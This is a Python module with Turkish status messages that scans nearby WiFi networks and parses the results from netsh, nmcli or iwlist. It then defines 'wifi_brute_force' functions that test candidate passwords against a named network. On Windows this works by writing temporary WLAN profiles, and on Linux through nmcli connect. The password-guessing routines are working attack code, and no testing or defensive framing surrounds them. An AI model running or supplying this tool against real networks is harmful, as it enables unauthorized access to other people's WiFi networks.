import re
import sys
import time
import subprocess
import asyncio
import tempfile
import xml.etree.ElementTree as ET
import xml.sax.saxutils
from dataclasses import dataclass, field
from typing import List, Optional, Tuple
from pathlib import Path


@dataclass
class WifiNetwork:
    ssid: str
    bssid: str = ""
    signal: int = 0
    channel: int = 0
    security: str = ""
    band: str = ""


def _run(cmd: list, timeout: float = 15) -> Tuple[int, str, str]:
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return r.returncode, r.stdout.strip(), r.stderr.strip()
    except subprocess.TimeoutExpired:
        return -1, "", "timeout"
    except FileNotFoundError:
        return -1, "", f"command not found: {cmd[0]}"
    except Exception as e:
        return -1, "", str(e)


def _parse_windows_scan(output: str) -> List[WifiNetwork]:
    networks = []
    current_ssid = ""
    current_auth = ""
    current_enc = ""
    for line in output.splitlines():
        line = line.strip()
        if not line:
            continue
        ssid_m = re.match(r'^SSID\s+\d+\s*:\s*(.+)$', line, re.IGNORECASE)
        if ssid_m:
            current_ssid = ssid_m.group(1).strip()
            continue
        auth_m = re.match(r'^Authentication\s*:\s*(.+)$', line, re.IGNORECASE)
        if auth_m:
            current_auth = auth_m.group(1).strip()
            continue
        enc_m = re.match(r'^Encryption\s*:\s*(.+)$', line, re.IGNORECASE)
        if enc_m:
            current_enc = enc_m.group(1).strip()
            continue
        bssid_m = re.match(r'^BSSID\s+\d+\s*:\s*([0-9a-fA-F:]+)$', line)
        if bssid_m:
            bssid = bssid_m.group(1).strip().lower()
            nw = WifiNetwork(
                ssid=current_ssid,
                bssid=bssid,
                security=f"{current_auth} / {current_enc}" if current_enc else current_auth,
            )
            networks.append(nw)
            continue
        if bssid_m is None and networks:
            sig_m = re.match(r'^Signal\s*:\s*(\d+)%?', line, re.IGNORECASE)
            if sig_m:
                networks[-1].signal = int(sig_m.group(1))
                continue
            ch_m = re.match(r'^Channel\s*:\s*(\d+)', line, re.IGNORECASE)
            if ch_m:
                networks[-1].channel = int(ch_m.group(1))
                continue
            radio_m = re.match(r'^Radio type\s*:\s*(.+)$', line, re.IGNORECASE)
            if radio_m:
                networks[-1].band = radio_m.group(1).strip()
                continue
    return networks


def _parse_linux_scan(output: str) -> List[WifiNetwork]:
    networks = []
    for line in output.splitlines():
        line = line.strip()
        if not line or line.startswith("IN-USE"):
            continue
        fields = line.split(":")
        if len(fields) >= 5:
            parts = line.split()
            if len(parts) < 6:
                continue
            in_use = parts[0]
            bssid = parts[1] if not parts[0].startswith("*") else parts[1]
            ssid_start = 2
            if parts[0] in ("*", " "):
                bssid = parts[1]
                ssid_start = 2
            signal = 0
            channel = 0
            security = ""
            for i, p in enumerate(parts):
                if p.isdigit() and 1 <= int(p) <= 200:
                    if 10 <= int(p) <= 200 and signal == 0:
                        signal = int(p)
                    elif 1 <= int(p) <= 200:
                        channel = int(p)
                if p.startswith("WPA") or p == "WEP" or p.startswith("WPA2") or p.startswith("WPA3"):
                    security = p
            ssid_parts = []
            for p in parts[ssid_start:]:
                if p.isdigit() and 1 <= int(p) <= 200:
                    break
                if p.startswith("Infra") or p.startswith("Ad-Hoc"):
                    break
                ssid_parts.append(p)
            ssid = " ".join(ssid_parts).strip()
            if ssid and bssid and ":" in bssid:
                networks.append(WifiNetwork(ssid=ssid, bssid=bssid.lower(), signal=signal, channel=channel, security=security))
    return networks


_IS_WSL = False
if sys.platform != "win32":
    try:
        uname = subprocess.run(["uname", "-r"], capture_output=True, text=True, timeout=2).stdout
        _IS_WSL = "microsoft" in uname.lower() or "wsl" in uname.lower()
    except Exception:
        pass


def scan_wifi() -> List[WifiNetwork]:
    if _IS_WSL:
        raise RuntimeError("WSL uzerinden WiFi tarama yapilamaz. Bu komutu Windows tarafinda calistirin.")
    if sys.platform == "win32":
        code, out, err = _run(["netsh", "wlan", "show", "networks", "mode=bssid"], timeout=15)
        if code != 0:
            if "Wireless AutoConfig Service" in err or "wired" in err.lower() or "not running" in err.lower():
                raise RuntimeError("WLAN servisi calismiyor. 'netsh wlan start hostednetwork' veya servislerden baslatin.")
            raise RuntimeError(f"WiFi tarama basarisiz: {err or out}")
        return _parse_windows_scan(out)

    else:
        code, out, err = _run(["nmcli", "-t", "-f", "SSID,BSSID,SIGNAL,CHAN,SECURITY", "dev", "wifi", "list"], timeout=15)
        if code == 0 and out:
            networks = []
            for line in out.splitlines():
                parts = line.split(":")
                if len(parts) >= 5:
                    ssid = parts[0].strip()
                    bssid = parts[1].strip().replace("\\:", ":")
                    signal = int(parts[2]) if parts[2].isdigit() else 0
                    channel = int(parts[3]) if parts[3].isdigit() else 0
                    security = parts[4].strip()
                    if security == "" or security == "--":
                        security = "Open"
                    if ssid:
                        networks.append(WifiNetwork(ssid=ssid, bssid=bssid, signal=signal, channel=channel, security=security))
            return networks

        code2, out2, _ = _run(["nmcli", "dev", "wifi", "list"], timeout=15)
        if code2 == 0 and out2:
            return _parse_linux_scan(out2)

        code3, out3, _ = _run(["sudo", "iwlist", "scan"], timeout=15)
        if code3 == 0 and out3:
            return _parse_iwlist(out3)

        raise RuntimeError("WiFi tarama icin nmcli veya iwlist bulunamadi. network-manager veya wireless-tools kurun.")


def _parse_iwlist(output: str) -> List[WifiNetwork]:
    networks = []
    current = None
    for line in output.splitlines():
        line = line.strip()
        if "Cell" in line and "Address" in line:
            if current:
                networks.append(current)
            mac = re.search(r'Address:\s*([0-9A-Fa-f:]+)', line)
            current = WifiNetwork(ssid="<hidden>", bssid=mac.group(1).lower() if mac else "")
        elif current:
            essid = re.search(r'ESSID:"(.+)"', line)
            if essid:
                current.ssid = essid.group(1)
            sig = re.search(r'Signal level[=:]\s*(-?\d+)\s*dBm', line, re.IGNORECASE)
            if sig:
                dbm = int(sig.group(1))
                current.signal = min(100, max(0, (dbm + 100) * 2))
            qual = re.search(r'Quality[=:]\s*(\d+)/\d+', line, re.IGNORECASE)
            if qual:
                current.signal = int(int(qual.group(1)) * 100 / 70)
            ch = re.search(r'Channel[=:]\s*(\d+)', line, re.IGNORECASE)
            if ch:
                current.channel = int(ch.group(1))
            enc = re.search(r'Encryption key:(on|off)', line, re.IGNORECASE)
            if enc:
                current.security = "WPA/WPA2" if enc.group(1).lower() == "on" else "Open"
    if current:
        networks.append(current)
    return networks


def wifi_brute_force_windows(ssid: str, password: str, timeout: float = 10) -> Tuple[bool, str]:
    escaped_ssid = xml.sax.saxutils.escape(ssid)
    escaped_password = xml.sax.saxutils.escape(password)

    profile_xml = f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{escaped_ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{escaped_ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>manual</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{escaped_password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""

    profile_path = Path(tempfile.gettempdir()) / f"_netw_pwn_{hash(ssid) & 0xFFFF:04x}.xml"
    profile_path.write_text(profile_xml, encoding="utf-8")

    try:
        code, out, err = _run(["netsh", "wlan", "add", "profile", f"filename={profile_path}"], timeout=5)
        if code != 0:
            return False, f"Profil eklenemedi: {err}"

        code, out, err = _run(["netsh", "wlan", "connect", f"name={ssid}"], timeout=5)
        if code != 0:
            _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
            return False, f"Baglanilamadi: {err}"

        time.sleep(3)

        code, out, err = _run(["netsh", "wlan", "show", "interfaces"], timeout=5)
        if code == 0:
            for line in out.splitlines():
                if "State" in line and "connected" in line.lower():
                    if ssid.lower() in out.lower():
                        _run(["netsh", "wlan", "disconnect"], timeout=5)
                        _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
                        profile_path.unlink(missing_ok=True)
                        return True, "Baglanti basarili - parola dogru"
            _run(["netsh", "wlan", "disconnect"], timeout=5)
        _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
        profile_path.unlink(missing_ok=True)
        return False, "Kimlik dogrulama basarisiz"
    except Exception as e:
        _run(["netsh", "wlan", "delete", "profile", f"name={ssid}"], timeout=5)
        profile_path.unlink(missing_ok=True)
        return False, str(e)


def wifi_brute_force_linux(ssid: str, password: str, timeout: float = 10) -> Tuple[bool, str]:
    code, out, err = _run(
        ["nmcli", "dev", "wifi", "connect", ssid, "password", password],
        timeout=timeout
    )
    if code == 0 and "successfully" in out.lower():
        return True, "Baglanti basarili - parola dogru"
    if "secrets were required" in err.lower() or "no network with ssid" in err.lower():
        return False, "Ag bulunamadi"
    if "incorrect" in err.lower() or "invalid" in err.lower() or "wrong" in err.lower():
        return False, "Kimlik dogrulama basarisiz"
    if "Error" in err:
        return False, err.split(":")[-1].strip() if ":" in err else err
    return False, err or out or "baglanti basarisiz"


def wifi_brute_force(ssid: str, password: str, bssid: str = "", timeout: float = 12) -> Tuple[bool, str]:
    if sys.platform == "win32":
        return wifi_brute_force_windows(ssid, password, timeout)
    else:
        return wifi_brute_force_linux(ssid, password, timeout)
